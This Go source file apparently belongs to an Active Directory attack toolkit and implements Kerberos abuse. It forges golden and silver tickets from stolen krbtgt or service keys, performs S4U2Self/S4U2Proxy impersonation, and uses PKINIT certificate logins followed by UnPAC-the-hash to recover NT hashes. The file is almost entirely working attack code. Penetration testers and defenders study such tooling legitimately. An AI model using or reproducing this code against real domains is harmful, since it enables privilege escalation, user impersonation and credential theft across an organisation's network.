package kerberos

import (
	"crypto/rsa"
	"crypto/x509"
	"encoding/hex"
	"encoding/pem"
	"fmt"
	"os"
	"strings"
	"time"

	"github.com/Ganron007/AD-IOE/internal/core/fsutil"
	mkerberos "github.com/TheManticoreProject/Manticore/network/kerberos/v5"
)

// ForgeOptions describes a golden or silver ticket to forge.
type ForgeOptions struct {
	Realm                string
	Username             string
	DomainSID            string
	UserRID              uint32
	PrimaryGroupRID      uint32
	GroupRIDs            []uint32
	ExtraSIDs            []string
	LogonDomainName      string
	LogonServer          string
	KeyHex               string
	KeyEType             int
	SPN                  string
	OutKirbi             string
	OldPAC               bool
	ExtraPAC             bool
	ExtendedKDCSignature bool
	KvNo                 int
	SessionKey           []byte
	SessionEType         int
	StartTime            time.Time
	EndTime              time.Time
	RenewTill            time.Time
	UserAccountControl   uint32
}

func forge(opts ForgeOptions, silver bool) (string, error) {
	if strings.TrimSpace(opts.Realm) == "" || strings.TrimSpace(opts.Username) == "" || strings.TrimSpace(opts.DomainSID) == "" {
		return "", fmt.Errorf("kerberos: realm, username and domain SID are required")
	}
	key := strings.TrimSpace(opts.KeyHex)
	if i := strings.LastIndex(key, ":"); i >= 0 {
		key = strings.TrimSpace(key[i+1:])
	}
	keyBytes, err := hex.DecodeString(key)
	if err != nil || len(keyBytes) == 0 {
		return "", fmt.Errorf("kerberos: invalid key hex")
	}
	etype := opts.KeyEType
	if etype == 0 {
		if len(keyBytes) == 32 {
			etype = 18
		} else if len(keyBytes) == 16 {
			etype = 23
		}
	}
	if silver && strings.TrimSpace(opts.SPN) == "" {
		return "", fmt.Errorf("kerberos: SPN is required for a silver ticket")
	}
	if strings.TrimSpace(opts.OutKirbi) == "" {
		return "", fmt.Errorf("kerberos: output kirbi path is required")
	}
	fo := mkerberos.ForgeOptions{
		Realm: strings.ToUpper(strings.TrimSpace(opts.Realm)), Username: strings.TrimSpace(opts.Username),
		DomainSID: strings.TrimSpace(opts.DomainSID), UserRID: opts.UserRID, PrimaryGroupRID: opts.PrimaryGroupRID,
		GroupRIDs: opts.GroupRIDs, ExtraSIDs: opts.ExtraSIDs, LogonDomainName: opts.LogonDomainName,
		LogonServer: opts.LogonServer, Key: keyBytes, KeyEType: etype, OldPAC: opts.OldPAC,
		ExtraPAC: opts.ExtraPAC, ExtendedKDCSignature: opts.ExtendedKDCSignature, KvNo: opts.KvNo,
		SessionKey: opts.SessionKey, SessionEType: opts.SessionEType, StartTime: opts.StartTime,
		EndTime: opts.EndTime, RenewTill: opts.RenewTill, UserAccountControl: opts.UserAccountControl,
	}
	var ft *mkerberos.ForgedTicket
	if silver {
		ft, err = mkerberos.ForgeSilver(fo, strings.TrimSpace(opts.SPN))
	} else {
		ft, err = mkerberos.ForgeGolden(fo)
	}
	if err != nil {
		return "", fmt.Errorf("kerberos: forge ticket: %w", err)
	}
	blob, err := ft.KirbiBytes()
	if err != nil {
		return "", fmt.Errorf("kerberos: serialize kirbi: %w", err)
	}
	if err := fsutil.WriteFileAtomic0600(opts.OutKirbi, blob); err != nil {
		return "", fmt.Errorf("kerberos: write kirbi: %w", err)
	}
	kind := "golden"
	if silver {
		kind = "silver"
	}
	return fmt.Sprintf("%s ticket forged for %s and written to %s", kind, opts.Username, opts.OutKirbi), nil
}

// ForgeGoldenTicket forges a golden ticket from krbtgt key material.
func ForgeGoldenTicket(opts ForgeOptions) (string, error) { return forge(opts, false) }

// ForgeSilverTicket forges a silver service ticket from a service account key.
func ForgeSilverTicket(opts ForgeOptions) (string, error) { return forge(opts, true) }

// S4U2SelfTicket requests a service ticket on behalf of impersonateUser.
func S4U2SelfTicket(opts ClientOptions, impersonateUser, impersonateRealm string) (string, []byte, error) {
	if strings.TrimSpace(impersonateUser) == "" {
		return "", nil, fmt.Errorf("kerberos: impersonated user is required")
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", nil, err
	}
	if err := ensureTGT(kc); err != nil {
		return "", nil, err
	}
	_, raw, _, _, err := kc.S4U2Self(impersonateUser, impersonateRealm)
	if err != nil {
		return "", nil, fmt.Errorf("kerberos: S4U2Self: %w", err)
	}
	return fmt.Sprintf("S4U2Self ticket obtained for %s (%d bytes)", impersonateUser, len(raw)), raw, nil
}

// S4U2ProxyTicket performs S4U2Self for impersonateUser and uses the resulting
// ticket to request a service ticket for targetSPN.
func S4U2ProxyTicket(opts ClientOptions, impersonateUser, impersonateRealm, targetSPN string) (string, []byte, error) {
	if strings.TrimSpace(targetSPN) == "" {
		return "", nil, fmt.Errorf("kerberos: target SPN is required")
	}
	kc, err := buildClient(opts)
	if err != nil {
		return "", nil, err
	}
	if err := ensureTGT(kc); err != nil {
		return "", nil, err
	}
	_, selfRaw, _, _, err := kc.S4U2Self(impersonateUser, impersonateRealm)
	if err != nil {
		return "", nil, fmt.Errorf("kerberos: S4U2Self: %w", err)
	}
	_, raw, _, _, err := kc.S4U2Proxy(targetSPN, selfRaw)
	if err != nil {
		return "", nil, fmt.Errorf("kerberos: S4U2Proxy: %w", err)
	}
	return fmt.Sprintf("S4U2Proxy ticket obtained for %s to %s", impersonateUser, targetSPN), raw, nil
}

// PKINITOptions configures a certificate-based TGT request.
type PKINITOptions struct {
	Username    string
	Realm       string
	KDC         string
	CertPath    string
	KeyPath     string
	PFXPath     string
	PFXPassword string
	OutCCache   string
	// KDC trust policy. Secure callers must pin the KDC certificate or supply
	// at least one trusted CA anchor. InsecureSkipKDCVerification is an
	// explicit lab-only opt-out and cannot be combined with trust anchors.
	KDCCertPath                 string
	KDCAnchorPaths              []string
	InsecureSkipKDCVerification bool
}

// PKINITGetTGT authenticates with a certificate and private key via PKINIT,
// obtains a TGT, optionally saves the ccache, and runs UnPAC-the-hash to return
// the account's NT hash.
func PKINITGetTGT(opts PKINITOptions) (ntHashHex string, err error) {
	if strings.TrimSpace(opts.Username) == "" || strings.TrimSpace(opts.Realm) == "" || opts.KDC == "" {
		return "", fmt.Errorf("kerberos: username, realm and KDC are required")
	}
	var (
		certDER []byte
		key     *rsa.PrivateKey
	)
	if strings.TrimSpace(opts.PFXPath) != "" {
		certDER, key, err = LoadPFX(opts.PFXPath, opts.PFXPassword)
	} else {
		certDER, key, err = loadCertAndKey(opts.CertPath, opts.KeyPath)
	}
	if err != nil {
		return "", err
	}
	kc := mkerberos.NewClient(opts.Username, strings.ToUpper(strings.TrimSpace(opts.Realm)), strings.TrimSpace(opts.KDC))
	kc.WithPKINIT(key, certDER)
	if err := configurePKINITTrust(kc, opts); err != nil {
		return "", err
	}
	if err := kc.GetTGT(); err != nil {
		return "", fmt.Errorf("kerberos: PKINIT get TGT: %w", err)
	}
	if strings.TrimSpace(opts.OutCCache) != "" {
		cc, err := kc.ExportTGTCCache()
		if err != nil {
			return "", fmt.Errorf("kerberos: export PKINIT TGT ccache: %w", err)
		}
		blob, err := cc.Marshal()
		if err != nil {
			return "", fmt.Errorf("kerberos: encode PKINIT TGT ccache: %w", err)
		}
		if err := fsutil.WriteFileAtomic0600(opts.OutCCache, blob); err != nil {
			return "", fmt.Errorf("kerberos: save PKINIT TGT ccache: %w", err)
		}
	}
	_, nt, err := kc.UnPACTheHash()
	if err != nil {
		return "", fmt.Errorf("kerberos: UnPAC-the-hash: %w", err)
	}
	return hex.EncodeToString(nt), nil
}

func configurePKINITTrust(kc *mkerberos.KerberosClient, opts PKINITOptions) error {
	if kc == nil {
		return fmt.Errorf("kerberos: PKINIT client is required")
	}
	if opts.InsecureSkipKDCVerification && (strings.TrimSpace(opts.KDCCertPath) != "" || len(opts.KDCAnchorPaths) > 0) {
		return fmt.Errorf("kerberos: --insecure-pkinit cannot be combined with PKINIT KDC trust anchors")
	}
	hasTrustAnchor := false
	if strings.TrimSpace(opts.KDCCertPath) != "" {
		certs, err := loadPEMCertificates(opts.KDCCertPath)
		if err != nil {
			return fmt.Errorf("kerberos: load PKINIT KDC certificate: %w", err)
		}
		if len(certs) != 1 {
			return fmt.Errorf("kerberos: PKINIT KDC certificate file must contain exactly one certificate")
		}
		kc.WithPKINITKDCCert(certs[0].Raw)
		hasTrustAnchor = true
	}
	for _, path := range opts.KDCAnchorPaths {
		certs, err := loadPEMCertificates(path)
		if err != nil {
			return fmt.Errorf("kerberos: load PKINIT CA certificate: %w", err)
		}
		kc.WithPKINITAnchors(certs...)
		hasTrustAnchor = true
	}
	if opts.InsecureSkipKDCVerification {
		kc.InsecureSkipPKINITKDCSignatureCheck()
		return nil
	}
	if !hasTrustAnchor {
		return fmt.Errorf("kerberos: PKINIT requires --pkinit-kdc-cert, --pkinit-ca, or explicit --insecure-pkinit")
	}
	return nil
}

func loadPEMCertificates(path string) ([]*x509.Certificate, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	var certs []*x509.Certificate
	for len(data) > 0 {
		block, rest := pem.Decode(data)
		if block == nil {
			break
		}
		data = rest
		if block.Type != "CERTIFICATE" {
			continue
		}
		cert, err := x509.ParseCertificate(block.Bytes)
		if err != nil {
			return nil, err
		}
		certs = append(certs, cert)
	}
	if len(certs) == 0 {
		return nil, fmt.Errorf("no PEM certificates found")
	}
	return certs, nil
}

func loadCertAndKey(certPath, keyPath string) ([]byte, *rsa.PrivateKey, error) {
	if strings.TrimSpace(certPath) == "" || strings.TrimSpace(keyPath) == "" {
		return nil, nil, fmt.Errorf("kerberos: certificate and key paths are required")
	}
	certPEM, err := os.ReadFile(certPath)
	if err != nil {
		return nil, nil, fmt.Errorf("kerberos: read certificate: %w", err)
	}
	block, _ := pem.Decode(certPEM)
	if block == nil {
		return nil, nil, fmt.Errorf("kerberos: certificate PEM decode failed")
	}
	cert, err := x509.ParseCertificate(block.Bytes)
	if err != nil {
		return nil, nil, fmt.Errorf("kerberos: parse certificate: %w", err)
	}
	keyPEM, err := os.ReadFile(keyPath)
	if err != nil {
		return nil, nil, fmt.Errorf("kerberos: read private key: %w", err)
	}
	kb, _ := pem.Decode(keyPEM)
	if kb == nil {
		return nil, nil, fmt.Errorf("kerberos: private key PEM decode failed")
	}
	var key *rsa.PrivateKey
	if k, err := x509.ParsePKCS1PrivateKey(kb.Bytes); err == nil {
		key = k
	} else if k2, err2 := x509.ParsePKCS8PrivateKey(kb.Bytes); err2 == nil {
		rk, ok := k2.(*rsa.PrivateKey)
		if !ok {
			return nil, nil, fmt.Errorf("kerberos: private key is not RSA")
		}
		key = rk
	} else {
		return nil, nil, fmt.Errorf("kerberos: parse private key: %w", err)
	}
	return cert.Raw, key, nil
}

// RenewTGT obtains/uses a TGT and renews it.
func RenewTGT(opts ClientOptions) (string, error) {
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	if err := kc.Renew(); err != nil {
		return "", fmt.Errorf("kerberos: renew TGT: %w", err)
	}
	return fmt.Sprintf("TGT renewed for %s@%s", opts.Username, strings.ToUpper(opts.Realm)), nil
}

// ValidateTGT obtains/uses a TGT and validates it with the KDC.
func ValidateTGT(opts ClientOptions) (string, error) {
	kc, err := buildClient(opts)
	if err != nil {
		return "", err
	}
	if err := ensureTGT(kc); err != nil {
		return "", err
	}
	if err := kc.Validate(); err != nil {
		return "", fmt.Errorf("kerberos: validate TGT: %w", err)
	}
	return fmt.Sprintf("TGT validated for %s@%s", opts.Username, strings.ToUpper(opts.Realm)), nil
}
